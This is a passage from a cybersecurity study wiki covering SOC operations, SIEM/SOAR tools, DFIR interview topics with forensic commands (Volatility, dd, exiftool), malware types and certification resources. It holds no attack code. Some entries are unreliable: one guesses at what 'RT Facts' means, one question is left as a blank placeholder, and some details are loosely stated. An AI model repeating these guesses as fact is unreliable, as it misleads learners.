4. Server processes and responds
5. Response sent back to client

**Firewall Analysis:**
- Filter outbound traffic: `http.request`
- Monitor unusual destinations
- Check for data exfiltration patterns

---

## 🏢 Enterprise Security

### 🏗️ Network Infrastructure

**Username and Password Creation in Networks:**
- Centralized through Active Directory
- Password policies enforced via GPO (Group Policy Objects)
- Complexity requirements
- Expiration policies

**Domain Components:**
- Domain Name: `company.net`
- Domain Controller: Central authentication server
- Organizational Units (OUs): Logical groupings
- Group Policy: Centralized configuration

### 🎓 Career Development

**OEM Certifications:**
- More valuable than graduation alone
- Vendor-specific training (Palo Alto, Cisco, Fortinet)
- Helps entry into enterprise security companies
- Demonstrates practical skills

**Vendor List Management:**
- Track approved security vendors
- Maintain vendor contacts
- Document approved solutions
- Compliance tracking

---

## 🎯 SOC Operations

### 🔴 SOC vs NOC

**SOC (Security Operations Center):**
- Monitors security events
- Incident response
- Threat detection and analysis
- Security tool management

**NOC (Network Operations Center):**
- Monitors network performance
- Uptime and availability
- Bandwidth management
- Tools: Zabbix, PRTG, Nagios

### 🛡️ SIEM Systems

**What is SIEM?**
- Security Information and Event Management
- Centralizes log collection and analysis
- Real-time threat detection
- Compliance reporting

**Popular SIEM Solutions:**
* **Wazuh** – Open-source SIEM/XDR
* **IBM QRadar** – Enterprise SIEM
* **Splunk** – Log management and SIEM
* **ELK Stack** – Elasticsearch, Logstash, Kibana

**Agent vs Agentless:**
* **Agent-based:**
  - Software installed on endpoints
  - More detailed data collection
  - Higher resource usage
  - Better visibility

* **Agentless:**
  - No software installation
  - Uses protocols (WMI, SSH, SNMP)
  - Less invasive
  - Limited visibility

### 🤖 SOAR (Security Orchestration, Automation, and Response)

**SOAR vs SIEM:**
- **O (Orchestration)** – Connects multiple security tools
- **A (Automation)** – Automates repetitive tasks
- **R (Response)** – Automated incident response workflows

**SOAR Platform: Shuffle**
- Open-source SOAR platform
- Integration with Wazuh
- Playbook automation
- Incident response workflows

**Shuffle + Wazuh Integration:**
- Automated alert triage
- Enrichment workflows
- Automated containment actions
- Custom playbooks

### 🎯 [MITRE ATT&CK](https://attack.mitre.org/) Framework

**Essential for SOC:**
- Adversary tactics and techniques
- Threat intelligence mapping
- Detection gap analysis
- Incident investigation framework
- 🔗 [MITRE ATT&CK](https://attack.mitre.org/)

**Basic Necessity:**
- Understand attack lifecycle
- Map detections to techniques
- Communicate with common language
- Threat hunting methodology

---

## 🔍 DFIR Interview Preparation

### 📋 Core DFIR Concepts

**1. Chain of Custody**
- Documentation of evidence handling
- Prevents tampering accusations
- Legal admissibility requirement

**2. Physical vs Digital Data Acquisition**
- Physical: Bit-by-bit disk copy
- Digital/Logical: File-level copy
- Trade-offs: speed vs completeness

**3. GPT vs MBR**
| Feature | GPT | MBR |
|---------|-----|-----|
| Max partitions | 128 | 4 primary |
| Max disk size | 9.4 ZB | 2 TB |
| Redundancy | Backup partition table | Single table |
| UEFI support | Yes | Limited |

**4. RAM Dump Methods (FTK Imager)**
- Method 1: FTK Imager GUI capture
- Method 2: Command-line capture
- Method 3: Remote memory capture (FTK Enterprise)

**5. RAM Dump Analysis (Volatility 3)**
```bash
# Essential commands for interviews
vol.py -f memory.dmp windows.info      # System info
vol.py -f memory.dmp windows.pslist    # Process list
vol.py -f memory.dmp windows.pstree    # Process hierarchy
vol.py -f memory.dmp windows.netscan   # Network connections
vol.py -f memory.dmp windows.cmdline   # Commands executed
```

**6. Static vs Dynamic Analysis**
- **Static (Structure-based):**
  - Source code analysis
  - API calls inspection
  - Library analysis
  - Tools: Ghidra, IDA Pro

- **Dynamic (Behavior-based):**
  - Network analysis
  - Sandbox execution
  - API monitoring
  - Tools: Cuckoo, OllyDbg

**7. RT Facts (Artifacts)**
- RT likely means "Runtime Artifacts" or key forensic artifacts
- Common artifacts: registry keys, prefetch, event logs, timeline data

**8. Timeline Analysis**
- Chronological event reconstruction
- Correlating multiple data sources
- MAC times (Modified, Accessed, Changed)
- Super timeline creation (Plaso)

**9. ShellBags**
- Track folder access history
- Persist after deletion
- Registry location: `HKCU\Software\Microsoft\Windows\Shell`
- Show remote folder access

**10. [Question Blank - Fill Based on Interview Context]**

**11. NTFS (New Technology File System)**
- Default Windows file system
- Features: permissions, encryption, journaling, compression
- Master File Table (MFT) – Critical for forensics
- Alternate Data Streams (ADS) – Data hiding

**12. Creating Forensic Images**
- **FTK Imager** – GUI tool
- **dd** – `dd if=/dev/sda of=image.dd bs=4M`
- **Guymager** – Linux GUI imaging
- **Verification:** Hash comparison (MD5/SHA256)

### 📁 File System Knowledge

**Android File Systems:**
- ext4 (most common for userdata)
- F2FS (Flash-Friendly File System)
- YAFFS2 (older devices)

**Mac File Systems:**
- APFS (current default)
- HFS+ (legacy)
- Case-sensitive variants

**iOS File Systems:**
- APFS (iOS 10.3+)
- HFS+ (older iOS versions)

### 🗝️ Registry Analysis

**What is Windows Registry?**
- Hierarchical database of Windows settings
- Stores user/system configurations
- Critical for forensics investigations

**Class Information:**
- Registry key classes
- CLSID (Class Identifier) for COM objects
- ShellBags class data

**Registry Analysis Tools:**
- Registry Explorer (Eric Zimmerman)
- RegRipper
- Registry Decoder

### 📸 EXIF Data

**What is EXIF?**
- Exchangeable Image File Format
- Metadata embedded in images
- Contains: GPS, camera settings, timestamps, device info

**Extraction Tool:**
- **EXIFtool** – [[Download](https://exiftool.org/)](https://exiftool.org/)

```bash
exiftool image.jpg               # View all EXIF
exiftool -GPS* image.jpg         # GPS data only
exiftool -all= image.jpg         # Remove all metadata
```

### 🦠 Malware Knowledge

**Malware Types:**
- **Trojan** – Disguised malware
- **Keylogger** – Records keystrokes
- **Cryptominer** – Uses resources for mining
- **Ransomware** – Encrypts files for ransom
- **RAT** – Remote Access Trojan

**Document-Based Malware:**
- Malicious macros in Office docs
- PDF exploits
- Tools: oletools, pdfid, pdf-parser

### 🔧 Forensic Tools Knowledge

**OS Forensics Tools:**
- **Oxygen Forensics** – Mobile/computer forensics
- **ADB** – Android Debug Bridge
- **Belkasoft Evidence Center** – Multi-platform forensics
- **Magnet AXIOM** – Digital investigation platform

**Belka GPT:**
- AI-powered analysis in Belkasoft
- Automated evidence interpretation
- Natural language queries for forensic data

### 🎯 VAPT & Network Engineering

**[OWASP Top 10](https://owasp.org/www-project-top-ten/):**
- Web application security risks
- Essential for VAPT professionals
- Updated regularly
- 🔗 [OWASP Top 10](https://owasp.org/www-project-top-ten/)

**Network Engineering Basics:**
- All network protocols (TCP/IP, DNS, DHCP, etc.)
- Firewall configuration
- Rule creation and management
- ACL (Access Control Lists)

---

## 📚 Additional Resources

### **🔗 Essential Cybersecurity Resources:**

**MITRE ATT&CK Framework**
- **URL:** https://attack.mitre.org/
- **Purpose:** Comprehensive knowledge base of adversary tactics and techniques
- **Use Cases:** Threat modeling, detection development, incident response
- **Features:** Technique descriptions, mitigation strategies, detection methods

**NIST Cybersecurity Framework**
- **URL:** https://www.nist.gov/cyberframework
- **Purpose:** Risk-based approach to cybersecurity management
- **Framework Functions:** Identify, Protect, Detect, Respond, Recover
- **Applications:** Organizational cybersecurity program development

**SANS Digital Forensics & Incident Response (DFIR)**
- **URL:** https://www.sans.org/cyber-aces/
- **Purpose:** Training and certification in digital forensics
- **Courses:** FOR508, FOR610, FOR572, FOR585
- **Resources:** Cheat sheets, tools, methodologies

**CISA (Cybersecurity and Infrastructure Security Agency)**
- **URL:** https://www.cisa.gov/
- **Purpose:** National cybersecurity guidance and alerts
- **Resources:** Vulnerability advisories, best practices, incident reporting
- **Tools:** Known Exploited Vulnerabilities Catalog

**Hacking Articles**
- **URL:** https://www.hackingarticles.in/
- **Content:** Comprehensive penetration testing tutorials
- **Topics:** Web application security, privilege escalation, forensics
- **Value:** Step-by-step attack demonstrations and defensive techniques

**REMnux Malware Analysis Distribution**
- **URL:** https://remnux.org/
- **Purpose:** Specialized Linux distribution for malware analysis
- **Tools:** 100+ pre-installed analysis tools
- **Documentation:** Extensive guides and tutorials

**XDA Forums**
- **URL:** https://www.xda-developers.com/
- **Purpose:** Mobile forensics and Android development
- **Content:** Latest updates, exploits, forensic techniques
- **Value:** Community-driven mobile security knowledge

### **🎓 Professional Development:**

**DFIR Certifications:**
- **GCFE:** GIAC Certified Forensic Examiner
- **GCFA:** GIAC Certified Forensic Analyst
- **GCTI:** GIAC Cyber Threat Intelligence
- **EnCE:** EnCase Certified Examiner

**SOC Operations:**
- **GCIH:** GIAC Certified Incident Handler
- **CySA+:** CompTIA Cybersecurity Analyst
- **Security+:** CompTIA Security+

**VAPT:**
- **OSCP:** Offensive Security Certified Professional
- **CEH:** Certified Ethical Hacker
- **eWPT:** eLearnSecurity Web Penetration Tester

**Online Training Platforms:**
- **Cybrary:** Free cybersecurity training
- **Pluralsight:** Technology skill development
- **TryHackMe:** Gamified cybersecurity learning
- **HackTheBox:** Penetration testing labs

**Practice Environments:**
- **VulnHub:** Vulnerable VMs for practice
- **TryHackMe:** Gamified learning
- **HackTheBox:** CTF challenges
- **OverTheWire:** Wargames

---

**⚠️ Legal Disclaimer:** 
This wiki is intended for **educational purposes only**. All tools, techniques, and examples should only be used on systems you own or have explicit written permission to test. Unauthorized use of these techniques may violate local, state, and federal laws. Always follow responsible disclosure practices and obtain proper authorization before conducting any security testing.

**📜 License:** This content is provided under the MIT License for educational and research purposes.

**🔄 Last Updated:** December 2024

---

**🎓 Continuous Learning:**
- Stay updated with latest CVEs
- Practice in legal lab environments
- Join security communities
- Contribute to open-source tools
- Maintain ethical standards

---

*Maintained by: Cybersecurity Research Community*